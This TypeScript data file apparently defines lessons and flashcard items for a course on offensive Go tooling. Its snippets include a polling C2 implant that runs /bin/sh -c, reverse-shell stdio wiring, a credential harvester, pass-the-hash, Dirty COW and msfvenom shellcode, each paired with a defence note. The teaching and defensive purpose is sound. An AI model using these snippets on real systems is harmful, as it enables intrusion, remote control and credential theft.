        body: "Injected ancillary chunks of unknown type, unexpected file-size growth, and high-entropy data after IDAT betray PNG steganography. Re-encoding images server-side (which drops unknown chunks) strips the payload entirely.",
        callout: { kind: "defense", text: "Flag PNGs with unknown ancillary chunks, size anomalies, or high-entropy trailing data; re-encode/normalize uploaded images to strip hidden ancillary-chunk payloads." },
      },
    },
  },
  {
    id: "B14",
    chapterId: "bh-go-c14",
    moduleCode: "B14",
    order: 1,
    title: "Building a Command-and-Control RAT",
    summary: "Define protobuf services, compile with protoc, and build a gRPC C2 server brokering channels between a polling Implant and an Admin client that runs os/exec tasks.",
    atomIds: ["b14-proto", "b14-server-broker", "b14-implant-poll", "b14-admin"],
    beats: {
      concept: {
        heading: "A typed C2 over gRPC",
        body: "A <span class=\"mono\">.proto</span> file defines the <span class=\"mono\">Implant</span> and <span class=\"mono\">Admin</span> services and message types; <span class=\"mono\">protoc</span> generates the Go stubs. The server brokers between the two over Go channels — the admin queues a task, the implant polls for it, runs it with <span class=\"mono\">os/exec</span>, and returns output.",
      },
      manualDo: {
        heading: "Define the services in protobuf",
        body: "Declare the message and the two services, then run <span class=\"mono\">protoc</span> to generate the gRPC stubs both ends import.",
        block: { lang: "protobuf", label: "implant.proto", code: "message Command { string in = 1; string out = 2; }\nservice Implant {\n  rpc FetchCommand(Empty) returns (Command);\n  rpc SendOutput(Command) returns (Empty);\n}\nservice Admin {\n  rpc RunCommand(Command) returns (Command);\n}" },
      },
      automate: {
        heading: "Polling implant runs tasks via os/exec",
        body: "The implant loops: ask the server for a command, execute it with <span class=\"mono\">os/exec</span>, and ship the output back — the full C2 task loop against the lab.",
        block: { lang: "go", label: "implant.go", code: "for {\n  cmd, _ := client.FetchCommand(ctx, &pb.Empty{})\n  if cmd.In != \"\" {\n    out, _ := exec.Command(\"/bin/sh\", \"-c\", cmd.In).CombinedOutput()\n    client.SendOutput(ctx, &pb.Command{Out: string(out)})\n  }\n  time.Sleep(5 * time.Second)\n}" },
      },
      defend: {
        heading: "Detecting and disrupting the RAT",
        body: "A polling implant produces regular beaconing to one gRPC endpoint with low-jitter intervals — the classic C2 signature. <span class=\"mono\">os/exec</span> of <span class=\"mono\">/bin/sh -c</span> spawned by a network daemon is an EDR red flag; TLS inspection and egress allow-listing break the channel.",
        callout: { kind: "defense", text: "Flag periodic low-jitter beacons to a single endpoint and network daemons spawning /bin/sh -c (os/exec); egress allow-listing + TLS inspection on the gRPC channel disrupt the RAT." },
      },
    },
  },
];

export const goAtoms: Atom[] = [
  // ── B1 ──
  mkAtom({ id: "b1-goroutine", lessonId: "B1", skillNodeId: "sn-go-fund", kind: "concept", title: "Goroutines & channels", chapter: 1, listingRef: "Ch.1", exact: "go worker(jobs, results); for r := range results { ... }", explainer: "Lightweight concurrency plus channels is why Go scanners and C2 handlers scale to thousands of connections cheaply.", difficulty: "beginner", state: "captured", xp: 30, srs: true }),
  mkAtom({ id: "b1-jsontag", lessonId: "B1", skillNodeId: "sn-go-fund", kind: "command", title: "JSON/XML struct tags", chapter: 1, listingRef: "Ch.1", exact: "type Host struct { IP string `json:\"ip\"` }", explainer: "Field tags map Go names to wire names for encoding/json and encoding/xml — the backbone of every API client and C2 message.", difficulty: "beginner", state: "captured", xp: 25, srs: true }),
  mkAtom({ id: "b1-crosscompile", lessonId: "B1", skillNodeId: "sn-go-fund", kind: "command", title: "Cross-compile with GOOS/GOARCH", chapter: 1, listingRef: "Ch.1", exact: "GOOS=linux GOARCH=amd64 go build -o agent .", explainer: "One source tree produces a static binary for any target OS/arch with nothing to install on the victim.", difficulty: "beginner", state: "available", xp: 30, srs: true }),
  mkAtom({ id: "b1-strip", lessonId: "B1", skillNodeId: "sn-go-fund", kind: "technique", title: "Strip symbols with -ldflags \"-w -s\"", chapter: 1, listingRef: "Ch.1", exact: "go build -ldflags \"-w -s\" -o agent .", explainer: "Dropping DWARF and the symbol table shrinks the dropper and raises the reversing cost.", difficulty: "beginner", state: "available", xp: 35, srs: true, mitigation: "Stripped Go binaries still expose .gopclntab/runtime strings; YARA + unsigned-static-binary heuristics detect them.", ethics: false }),

  // ── B2 ──
  mkAtom({ id: "b2-netdial", lessonId: "B2", skillNodeId: "sn-go-net", kind: "command", title: "net.Dial port probe", chapter: 2, listingRef: "Ch.2", exact: "c, err := net.Dial(\"tcp\", \"172.16.10.11:80\")", explainer: "A successful dial means the port is open — the atom every TCP scanner is built from.", difficulty: "beginner", state: "available", xp: 30, srs: true, mitigation: "Many short-lived connects from one source is the port-sweep signature; rate-limit and alert on dst-port fan-out.", ethics: false }),
  mkAtom({ id: "b2-workerpool", lessonId: "B2", skillNodeId: "sn-go-net", kind: "codeListing", title: "Worker-pool concurrent port scanner", chapter: 2, listingRef: "Listing 2", exact: "for i := 0; i < workers; i++ { go func(){ for p := range ports { net.Dial(...) } ; wg.Done() }() }", explainer: "A buffered worker pool gated by WaitGroup turns thousands of dials into a fast concurrent scan.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Connection-rate IDS signatures flag worker-pool sweeps; throttle to evade, in labs only.", ethics: false, oracle: { mode: "assertion", match: "set_equality", field: "open_ports", expected: [21, 80, 8080], normalize: ["sort", "unique", "int"] } }),
  mkAtom({ id: "b2-iocopy-proxy", lessonId: "B2", skillNodeId: "sn-go-net", kind: "technique", title: "io.Copy TCP proxy", chapter: 2, listingRef: "Ch.2", exact: "go io.Copy(upstream, client); io.Copy(client, upstream)", explainer: "Two io.Copy goroutines bridge two connections into a transparent TCP proxy/relay.", difficulty: "intermediate", state: "available", xp: 50, srs: true, mitigation: "Netflow with mirrored inbound/outbound byte counts on one host exposes a relay/proxy.", ethics: false }),
  mkAtom({ id: "b2-nc-exec", lessonId: "B2", skillNodeId: "sn-go-net", kind: "technique", title: "Netcat-style command exec relay", chapter: 2, listingRef: "Ch.2", exact: "cmd := exec.Command(\"/bin/sh\"); cmd.Stdin = conn; cmd.Stdout = conn", explainer: "Wiring a shell's stdio onto a net.Conn yields a netcat-style bind/reverse shell.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "A network socket as a shell's stdin/stdout is a reverse-shell EDR signal; egress allow-listing blocks the callback.", ethics: true }),

  // ── B3 ──
  mkAtom({ id: "b3-newrequest", lessonId: "B3", skillNodeId: "sn-go-http", kind: "command", title: "http.NewRequest + client.Do", chapter: 3, listingRef: "Ch.3", exact: "req, _ := http.NewRequest(\"GET\", url, nil); resp, _ := client.Do(req)", explainer: "Full control over method/headers/body before sending — the basis of every HTTP-based tool.", difficulty: "beginner", state: "available", xp: 30, srs: true, mitigation: "Default Go-http-client/1.1 User-Agent and high request rate flag automated clients.", ethics: false }),
  mkAtom({ id: "b3-shodan", lessonId: "B3", skillNodeId: "sn-go-http", kind: "toolInvocation", title: "Shodan host-lookup API client", chapter: 3, listingRef: "Ch.3", exact: "GET {api}/shodan/host/{ip}?key={key}", explainer: "Query host intelligence and decode the JSON into typed structs (lab uses a mock Shodan endpoint).", difficulty: "intermediate", state: "available", xp: 50, srs: false, mitigation: "Passive recon via third-party APIs leaves no trace on the target; reduce exposed attack surface and metadata.", ethics: false }),
  mkAtom({ id: "b3-msgrpc", lessonId: "B3", skillNodeId: "sn-go-http", kind: "toolInvocation", title: "Metasploit MSGRPC client", chapter: 3, listingRef: "Ch.3", exact: "msf.rpc(\"console.create\")", explainer: "Drive a Metasploit instance programmatically over its MSGRPC interface from Go.", difficulty: "advanced", state: "available", xp: 60, srs: false, mitigation: "Monitor for MSGRPC console activity and Meterpreter staging on the C2 host; restrict RPC to localhost.", ethics: true }),
  mkAtom({ id: "b3-goquery", lessonId: "B3", skillNodeId: "sn-go-http", kind: "codeListing", title: "goquery scraper + document metadata", chapter: 3, listingRef: "Listing 3", exact: "doc.Find(\"a[href]\").Each(func(_ int, s *goquery.Selection) { ... })", explainer: "Scrape pages and pull author/creator fields from harvested docx/xlsx to build a username list.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Scrub document metadata (exiftool) before publishing; detect scrapers by missing asset fetches.", ethics: false }),

  // ── B4 ──
  mkAtom({ id: "b4-mux", lessonId: "B4", skillNodeId: "sn-go-server", kind: "command", title: "gorilla/mux + negroni middleware", chapter: 4, listingRef: "Ch.4", exact: "r := mux.NewRouter(); n := negroni.Classic(); n.UseHandler(r)", explainer: "Pattern-routing plus a middleware chain is the server scaffolding for harvesters and C2 front-ends.", difficulty: "beginner", state: "available", xp: 30, srs: true, mitigation: "Inventory and monitor unexpected listeners/routes on internal hosts.", ethics: false }),
  mkAtom({ id: "b4-harvester", lessonId: "B4", skillNodeId: "sn-go-server", kind: "codeListing", title: "Credential harvester (cloned login)", chapter: 4, listingRef: "Listing 4", exact: "log.Printf(\"creds u=%s p=%s\", r.FormValue(\"user\"), r.FormValue(\"pass\")); http.Redirect(...)", explainer: "Serve a look-alike login template, capture posted creds, then redirect to the real site to avoid suspicion.", difficulty: "intermediate", state: "available", xp: 80, srs: false, mitigation: "Flag newly-registered look-alike domains and off-site login redirects; enforce phishing-resistant MFA.", ethics: true }),
  mkAtom({ id: "b4-ws-keylogger", lessonId: "B4", skillNodeId: "sn-go-server", kind: "technique", title: "WebSocket keylogger", chapter: 4, listingRef: "Ch.4", exact: "conn.WriteMessage(websocket.TextMessage, keystrokes)", explainer: "Stream injected keystrokes back over a persistent WebSocket from a compromised page.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Inspect long-lived WebSockets and a strict CSP blocks injected keylogger JS.", ethics: true }),
  mkAtom({ id: "b4-c2-mux", lessonId: "B4", skillNodeId: "sn-go-server", kind: "technique", title: "httputil C2 multiplexer", chapter: 4, listingRef: "Ch.4", exact: "&httputil.ReverseProxy{Director: func(r *http.Request){ r.URL.Host = implantFor(...) }}", explainer: "Multiplex many implant sessions through one front-end with httputil.ReverseProxy.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Constant per-request session headers and a host fronting many backends indicate a C2 multiplexer.", ethics: true }),

  // ── B5 ──
  mkAtom({ id: "b5-dns-query", lessonId: "B5", skillNodeId: "sn-go-dns", kind: "command", title: "miekg/dns query", chapter: 5, listingRef: "Ch.5", exact: "m.SetQuestion(dns.Fqdn(name), dns.TypeA); c.Exchange(m, \"10.1.0.2:53\")", explainer: "Build and send arbitrary DNS records — the primitive behind enumeration and tunnelling.", difficulty: "beginner", state: "available", xp: 30, srs: true, mitigation: "Monitor query volume per client; long high-entropy labels indicate abuse.", ethics: false }),
  mkAtom({ id: "b5-subbrute", lessonId: "B5", skillNodeId: "sn-go-dns", kind: "codeListing", title: "Concurrent subdomain guesser", chapter: 5, listingRef: "Listing 5", exact: "for sub := range wordlist { go resolve(sub+\".acme.lab\") }", explainer: "Resolve a wordlist concurrently and keep names that resolve into the 10.1.0.0/24 space.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "NXDOMAIN bursts from one resolver client reveal subdomain brute force; rate-limit per client.", ethics: false, oracle: { mode: "assertion", match: "set_equality", field: "resolved", expected: ["mail", "vpn", "intranet"], normalize: ["sort", "unique"] } }),
  mkAtom({ id: "b5-dns-server", lessonId: "B5", skillNodeId: "sn-go-dns", kind: "technique", title: "Custom DNS server", chapter: 5, listingRef: "Ch.5", exact: "dns.HandleFunc(\"c2.acme.lab.\", handler)", explainer: "Register a handler for a controlled zone — the server side of a DNS C2 channel.", difficulty: "advanced", state: "available", xp: 60, srs: false, mitigation: "Sinkhole/monitor authoritative answers from unexpected internal servers.", ethics: true }),
  mkAtom({ id: "b5-dns-tunnel", lessonId: "B5", skillNodeId: "sn-go-dns", kind: "technique", title: "DNS-tunnelling C2 proxy", chapter: 5, listingRef: "Ch.5", exact: "reply(w, r, txtRecord(nextTask(decodeLabel(name))))", explainer: "Encode C2 data into query labels and TXT answers so traffic rides allowed DNS.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "High TXT/NULL volume and high-entropy labels to one zone flag DNS tunnelling; restrict egress DNS to approved resolvers.", ethics: true }),

  // ── B6 ──
  mkAtom({ id: "b6-ntowfv2", lessonId: "B6", skillNodeId: "sn-go-smb", kind: "codeListing", title: "Compute NTOWFv2 / NTLMv2 response", chapter: 6, listingRef: "Listing 6", exact: "ntowf := ntowfV2(ntHash, user, domain)", explainer: "NTOWFv2 is the keyed MD5 over the NT hash — the value that makes pass-the-hash possible.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Enforce SMB signing and restrict NTLM; flag NTLM auth without preceding Kerberos.", ethics: true }),
  mkAtom({ id: "b6-spray", lessonId: "B6", skillNodeId: "sn-go-smb", kind: "technique", title: "SMB password spray", chapter: 6, listingRef: "Ch.6", exact: "for _, u := range users { smbAuth(\"172.16.10.12\", u, password) }", explainer: "One password across many accounts avoids lockout while finding a valid credential.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Correlate 4625 failures across many accounts from one source as a spray signature.", ethics: true }),
  mkAtom({ id: "b6-pth", lessonId: "B6", skillNodeId: "sn-go-smb", kind: "technique", title: "Pass-the-hash over SMB", chapter: 6, listingRef: "Ch.6", exact: "authenticate(conn, computeNTLMv2Response(ntowf, challenge, blob))", explainer: "Authenticate with the NT hash directly — no plaintext recovery required.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "NTLM logons with no interactive/Kerberos precursor indicate hash replay; enforce SMB signing + NTLM restriction.", ethics: true }),
  mkAtom({ id: "b6-ntlmv2-crack", lessonId: "B6", skillNodeId: "sn-go-smb", kind: "technique", title: "Crack a captured NTLMv2 response", chapter: 6, listingRef: "Ch.6", exact: "for w := range words { if ntlmv2(w, user, domain, chal) == captured { ... } }", explainer: "Offline-crack a captured NTLMv2 exchange against a wordlist to recover the password.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Enforce long/complex passwords so offline NTLMv2 cracking is infeasible; prefer Kerberos.", ethics: true }),

  // ── B7 ──
  mkAtom({ id: "b7-infoschema", lessonId: "B7", skillNodeId: "sn-go-pillage", kind: "codeListing", title: "Mine information_schema columns", chapter: 7, listingRef: "Listing 7", exact: "SELECT table_name, column_name FROM information_schema.columns", explainer: "Enumerate the entire schema with one query, no app knowledge required.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Audit information_schema queries and bulk reads from one DB session.", ethics: false }),
  mkAtom({ id: "b7-colregex", lessonId: "B7", skillNodeId: "sn-go-pillage", kind: "technique", title: "Regex column-sensitivity match", chapter: 7, listingRef: "Ch.7", exact: "re := regexp.MustCompile(`(?i)pass|ssn|card|secret`)", explainer: "Keep only columns whose names look sensitive to focus the dump.", difficulty: "beginner", state: "available", xp: 40, srs: true, mitigation: "Tokenize/encrypt sensitive columns at rest so a dump yields no plaintext.", ethics: false }),
  mkAtom({ id: "b7-filewalk", lessonId: "B7", skillNodeId: "sn-go-pillage", kind: "technique", title: "filepath.Walk secret hunter", chapter: 7, listingRef: "Ch.7", exact: "filepath.Walk(\"/\", func(p string, fi os.FileInfo, err error) error { ... })", explainer: "Recurse the filesystem once and surface files matching credential patterns (.env, id_rsa, *.kdbx).", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Alert on processes stat/opening thousands of files outside backup windows; restrict secret-file permissions.", ethics: false }),

  // ── B8 ──
  mkAtom({ id: "b8-pcap-open", lessonId: "B8", skillNodeId: "sn-go-packet", kind: "command", title: "pcap.OpenLive live capture", chapter: 8, listingRef: "Ch.8", exact: "handle, _ := pcap.OpenLive(\"eth0\", 1600, true, pcap.BlockForever)", explainer: "Open an interface in promiscuous mode to capture traffic for decoding.", difficulty: "intermediate", state: "available", xp: 40, srs: true, mitigation: "Promiscuous-mode NICs are detectable; switched networks + port security limit what a sniffer sees.", ethics: false }),
  mkAtom({ id: "b8-bpf", lessonId: "B8", skillNodeId: "sn-go-packet", kind: "command", title: "Set a BPF filter", chapter: 8, listingRef: "Ch.8", exact: "handle.SetBPFFilter(\"tcp port 21\")", explainer: "Narrow capture in-kernel before user space — faster and focused on the protocol of interest.", difficulty: "beginner", state: "available", xp: 35, srs: true, mitigation: "Encrypt traffic so even targeted capture yields nothing readable.", ethics: false }),
  mkAtom({ id: "b8-ftp-sniff", lessonId: "B8", skillNodeId: "sn-go-packet", kind: "codeListing", title: "Cleartext FTP credential sniffer", chapter: 8, listingRef: "Listing 8", exact: "if strings.HasPrefix(s, \"USER\") || strings.HasPrefix(s, \"PASS\") { fmt.Print(s) }", explainer: "FTP sends USER/PASS in the clear; pull them straight from the TCP payload.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Replace cleartext FTP with FTPS/SFTP so captured payloads carry no usable credentials.", ethics: true }),
  mkAtom({ id: "b8-syn-scan", lessonId: "B8", skillNodeId: "sn-go-packet", kind: "technique", title: "Raw SYN scanner", chapter: 8, listingRef: "Ch.8", exact: "tcp := layers.TCP{DstPort: p, SYN: true}; handle.WritePacketData(buf.Bytes())", explainer: "Send crafted SYNs and watch for SYN-ACKs to find open ports without finishing the handshake.", difficulty: "advanced", state: "available", xp: 70, srs: false, mitigation: "Many SYNs with no ACK completion from one source is the half-open scan signature.", ethics: true }),

  // ── B9 (weaponization: tierUnlock) ──
  mkAtom({ id: "b9-ftp-fuzz", lessonId: "B9", skillNodeId: "sn-go-exploit", kind: "codeListing", title: "WarFTPD overflow fuzzer", chapter: 9, listingRef: "Listing 9", exact: "fmt.Fprintf(c, \"USER %s\\r\\n\", strings.Repeat(\"A\", n))", explainer: "Grow the USER string until the lab WarFTPD service crashes, pinpointing the overflow offset.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "ASLR/DEP/stack canaries defeat the overflow; patch the vulnerable service.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b9-jboss-port", lessonId: "B9", skillNodeId: "sn-go-exploit", kind: "technique", title: "Port JBoss deserialization (Python→Go)", chapter: 9, listingRef: "Ch.9", exact: "post(jbossURL, msfvenomShellcode)", explainer: "Translate a Python deserialization exploit to Go, delivering msfvenom shellcode.", difficulty: "advanced", state: "available", xp: 100, srs: false, mitigation: "Patch the deserialization sink and block untrusted serialized objects; EDR flags msfvenom stagers.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b9-dirtycow-port", lessonId: "B9", skillNodeId: "sn-go-exploit", kind: "technique", title: "Port Dirty COW (C→Go) with Syscall6", chapter: 9, listingRef: "Ch.9", exact: "syscall.Syscall6(syscall.SYS_PWRITE64, fd, buf, n, off, 0, 0)", explainer: "Reproduce the CVE-2016-5195 race in Go with two goroutines on madvise and /proc/self/mem.", difficulty: "advanced", state: "available", xp: 120, srs: false, mitigation: "Patch the kernel to close Dirty COW; EDR flags writes to /proc/self/mem.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b9-shellcode", lessonId: "B9", skillNodeId: "sn-go-exploit", kind: "technique", title: "Embed msfvenom shellcode", chapter: 9, listingRef: "Ch.9", exact: "msfvenom -p linux/x64/exec CMD=id -f go", explainer: "Generate position-independent shellcode and embed it as a Go byte slice for the ported exploits.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Signature/behavioral detection of msfvenom payloads; W^X memory prevents execution of injected bytes.", ethics: true, tierUnlock: true }),

  // ── B10 ──
  mkAtom({ id: "b10-buildplugin", lessonId: "B10", skillNodeId: "sn-go-plugin", kind: "command", title: "Build with -buildmode=plugin", chapter: 10, listingRef: "Ch.10", exact: "go build -buildmode=plugin -o tomcat.so ./checks/tomcat", explainer: "Compile a check into a loadable .so so the scanner extends without recompiling the core.", difficulty: "intermediate", state: "available", xp: 40, srs: true, mitigation: "Restrict and integrity-check plugin directories; signed-plugin loading prevents rogue .so injection.", ethics: false }),
  mkAtom({ id: "b10-lookup", lessonId: "B10", skillNodeId: "sn-go-plugin", kind: "command", title: "plugin.Open + Lookup", chapter: 10, listingRef: "Ch.10", exact: "p, _ := plugin.Open(\"tomcat.so\"); sym, _ := p.Lookup(\"Check\")", explainer: "Load a plugin and resolve its exported symbol to call at runtime.", difficulty: "intermediate", state: "available", xp: 40, srs: true, mitigation: "Validate plugin provenance before Open; sandbox plugin execution.", ethics: false }),
  mkAtom({ id: "b10-lua", lessonId: "B10", skillNodeId: "sn-go-plugin", kind: "technique", title: "gopher-lua scripting", chapter: 10, listingRef: "Ch.10", exact: "L := lua.NewState(); L.SetGlobal(\"http_get\", L.NewFunction(httpGet))", explainer: "Embed a Lua interpreter so checks are editable scripts the binary never had to ship.", difficulty: "intermediate", state: "available", xp: 50, srs: false, mitigation: "Sandbox embedded Lua (no os/io globals) to limit script capability.", ethics: false }),
  mkAtom({ id: "b10-tomcat", lessonId: "B10", skillNodeId: "sn-go-plugin", kind: "technique", title: "Tomcat manager credential guessing", chapter: 10, listingRef: "Ch.10", exact: "http_get(\"http://172.16.10.11:8080/manager/html\", user, pass) == 200", explainer: "Brute the Tomcat manager login with default credential pairs to gain deploy access.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Bind /manager to localhost, remove default creds, and lock accounts after repeated 401s.", ethics: true }),

  // ── B11 ──
  mkAtom({ id: "b11-hashcrack", lessonId: "B11", skillNodeId: "sn-go-crypto", kind: "codeListing", title: "MD5/SHA256 wordlist cracker", chapter: 11, listingRef: "Listing 11", exact: "if fmt.Sprintf(\"%x\", sha256.Sum256([]byte(w))) == target { ... }", explainer: "Fast hashes fall to wordlists — the reason MD5/SHA256 must not store passwords.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Use a slow salted KDF (bcrypt/argon2) so wordlist cracking is infeasible.", ethics: true }),
  mkAtom({ id: "b11-hmac-ct", lessonId: "B11", skillNodeId: "sn-go-crypto", kind: "concept", title: "Constant-time HMAC compare", chapter: 11, listingRef: "Ch.11", exact: "hmac.Equal(macA, macB)", explainer: "Comparing MACs in constant time avoids the timing oracle a naive == would leak.", difficulty: "beginner", state: "available", xp: 30, srs: true }),
  mkAtom({ id: "b11-aescbc", lessonId: "B11", skillNodeId: "sn-go-crypto", kind: "command", title: "AES-CBC encrypt/decrypt", chapter: 11, listingRef: "Ch.11", exact: "cipher.NewCBCDecrypter(block, iv).CryptBlocks(pt, ct)", explainer: "Implement AES-CBC correctly (random IV, MAC) to avoid padding-oracle and tamper attacks.", difficulty: "intermediate", state: "available", xp: 40, srs: true }),
  mkAtom({ id: "b11-rc2-brute", lessonId: "B11", skillNodeId: "sn-go-crypto", kind: "technique", title: "RC2 40-bit brute + Luhn validation", chapter: 11, listingRef: "Ch.11", exact: "for key := uint64(0); key < (1<<40); key++ { if luhnValid(rc2Decrypt(ct, k)) { ... } }", explainer: "Export-grade 40-bit RC2 is brute-forceable; the Luhn check confirms a correctly-decrypted card number.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Disable export-grade RC2/40-bit ciphers entirely; require modern AEAD ciphers.", ethics: true }),

  // ── B12 (weaponization: tierUnlock) ──
  mkAtom({ id: "b12-lazydll", lessonId: "B12", skillNodeId: "sn-go-windows", kind: "command", title: "syscall.NewLazyDLL Win32 binding", chapter: 12, listingRef: "Ch.12", exact: "kernel32 := syscall.NewLazyDLL(\"kernel32.dll\"); p := kernel32.NewProc(\"OpenProcess\")", explainer: "Resolve Win32 exports on demand to call the native API directly from Go.", difficulty: "advanced", state: "available", xp: 50, srs: true, mitigation: "Monitor suspicious LoadLibrary/GetProcAddress of injection APIs from Go binaries.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b12-remoteinject", lessonId: "B12", skillNodeId: "sn-go-windows", kind: "technique", title: "CreateRemoteThread injection chain", chapter: 12, listingRef: "Ch.12", exact: "OpenProcess → VirtualAllocEx(RWX) → WriteProcessMemory → CreateRemoteThread", explainer: "The canonical four-call remote-process injection that runs shellcode in another process.", difficulty: "advanced", state: "available", xp: 120, srs: false, mitigation: "EDR/ETW on cross-process VirtualAllocEx(RWX)+WriteProcessMemory+CreateRemoteThread is high-fidelity.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b12-peparse", lessonId: "B12", skillNodeId: "sn-go-windows", kind: "codeListing", title: "PE parsing with debug/pe", chapter: 12, listingRef: "Listing 12", exact: "f, _ := pe.Open(\"target.exe\"); _ = f.Sections", explainer: "Read PE headers/sections to locate entry points and prepare reflective loading.", difficulty: "advanced", state: "available", xp: 60, srs: false, mitigation: "Image-load telemetry and signed-binary enforcement limit reflective PE abuse.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b12-srdi", lessonId: "B12", skillNodeId: "sn-go-windows", kind: "technique", title: "sRDI reflective DLL load (CGO)", chapter: 12, listingRef: "Ch.12", exact: "sRDI: convert DLL → position-independent shellcode → inject", explainer: "Turn a DLL into self-loading shellcode (via CGO) so it maps and runs in memory with no file on disk.", difficulty: "advanced", state: "available", xp: 100, srs: false, mitigation: "Flag executable memory regions with no file backing (reflective/sRDI loads) via EDR.", ethics: true, tierUnlock: true }),

  // ── B13 ──
  mkAtom({ id: "b13-pngchunks", lessonId: "B13", skillNodeId: "sn-go-stego", kind: "concept", title: "PNG chunk structure", chapter: 13, listingRef: "Ch.13", exact: "[length][type][data][crc] ... IEND", explainer: "A PNG is typed length-prefixed chunks with trailing CRCs; lowercase types are ancillary (skippable) cover.", difficulty: "intermediate", state: "available", xp: 35, srs: true }),
  mkAtom({ id: "b13-crc32", lessonId: "B13", skillNodeId: "sn-go-stego", kind: "command", title: "Recompute chunk CRC-32", chapter: 13, listingRef: "Ch.13", exact: "crc := crc32.ChecksumIEEE(append(ctype, data...))", explainer: "A correct CRC over type+data keeps the injected chunk parseable by viewers.", difficulty: "beginner", state: "available", xp: 30, srs: true }),
  mkAtom({ id: "b13-inject", lessonId: "B13", skillNodeId: "sn-go-stego", kind: "codeListing", title: "Inject ancillary chunk (imgInject)", chapter: 13, listingRef: "Listing 13", exact: "writeChunk(out, []byte(\"ruFr\"), payload, crc) // before IEND", explainer: "Splice a custom ancillary chunk before IEND so the image renders while carrying hidden bytes.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Re-encode/normalize uploaded images to strip unknown ancillary chunks.", ethics: true }),
  mkAtom({ id: "b13-xor", lessonId: "B13", skillNodeId: "sn-go-stego", kind: "technique", title: "XOR-obfuscate hidden payload", chapter: 13, listingRef: "Ch.13", exact: "obf := xorBytes(payload, key)", explainer: "XOR the payload before injection so the hidden bytes aren't trivially readable.", difficulty: "beginner", state: "available", xp: 40, srs: true, mitigation: "High-entropy trailing/ancillary data flags obfuscated stego payloads.", ethics: true }),

  // ── B14 (RAT: ethics + tierUnlock) ──
  mkAtom({ id: "b14-proto", lessonId: "B14", skillNodeId: "sn-go-c2", kind: "codeListing", title: "Define Implant/Admin .proto", chapter: 14, listingRef: "Listing 14", exact: "service Implant { rpc FetchCommand(Empty) returns (Command); }", explainer: "The .proto defines the typed C2 contract; protoc generates the Go gRPC stubs both ends use.", difficulty: "advanced", state: "available", xp: 60, srs: false, mitigation: "Detect protobuf/gRPC C2 by uniform message framing to a single endpoint.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b14-server-broker", lessonId: "B14", skillNodeId: "sn-go-c2", kind: "technique", title: "gRPC server channel broker", chapter: 14, listingRef: "Ch.14", exact: "tasks := make(chan *pb.Command); // admin queues, implant fetches", explainer: "The server brokers between admin and implant over Go channels — queue a task, hand it to the polling implant.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "Egress allow-listing + TLS inspection on the gRPC channel disrupt brokered C2.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b14-implant-poll", lessonId: "B14", skillNodeId: "sn-go-c2", kind: "technique", title: "Polling implant runs os/exec", chapter: 14, listingRef: "Ch.14", exact: "exec.Command(\"/bin/sh\", \"-c\", cmd.In).CombinedOutput()", explainer: "The implant beacons for tasks, runs them via os/exec, and returns output — the C2 task loop.", difficulty: "advanced", state: "available", xp: 110, srs: false, mitigation: "Flag periodic low-jitter beacons and network daemons spawning /bin/sh -c (os/exec).", ethics: true, tierUnlock: true }),
  mkAtom({ id: "b14-admin", lessonId: "B14", skillNodeId: "sn-go-c2", kind: "technique", title: "Admin client queues commands", chapter: 14, listingRef: "Ch.14", exact: "admin.RunCommand(ctx, &pb.Command{In: \"id\"})", explainer: "The operator's Admin client queues commands the server hands to the implant and returns output.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Restrict/monitor the C2 admin endpoint; alert on the operator-side gRPC traffic pattern.", ethics: true, tierUnlock: true }),
];

type MkAtomArgs = {
  id: string; lessonId: string; skillNodeId: string; kind: Atom["kind"]; title: string;
  chapter: number; listingRef?: string; exact: string; explainer: string;
  difficulty: Atom["difficulty"]; state: Atom["state"]; xp: number; srs: boolean;
  mitigation?: string; ethics?: boolean; tierUnlock?: boolean;
  oracle?: Atom["oracleSpec"]; triple?: Atom["triple"];
};

function mkAtom(a: MkAtomArgs): Atom {
  const offensive = a.kind === "technique" || a.kind === "toolInvocation" || a.kind === "codeListing";
  return {
    id: a.id,
    lessonId: a.lessonId,
    skillNodeId: a.skillNodeId,
    kind: a.kind,
    title: a.title,
    sourceCitation: { bookSlug: "black-hat-go", chapter: a.chapter, listingRef: a.listingRef },
    exactArtifact: a.exact,
    oracleSpec: a.oracle ?? null,
    explainer: a.explainer,
    mitigationNote: a.mitigation ?? (offensive ? "Carries a required detection/mitigation note in the Defend beat." : undefined),
    ethicsGateFlag: a.ethics ?? false,
    tierUnlockFlag: a.tierUnlock ?? false,
    toolVerbatim: true,
    gradeOnly: a.oracle ? "deterministic" : "rubric_only",
    srsEligible: a.srs,
    difficulty: a.difficulty,
    state: a.state,
    xp: a.xp,
    triple: a.triple,
  };
}
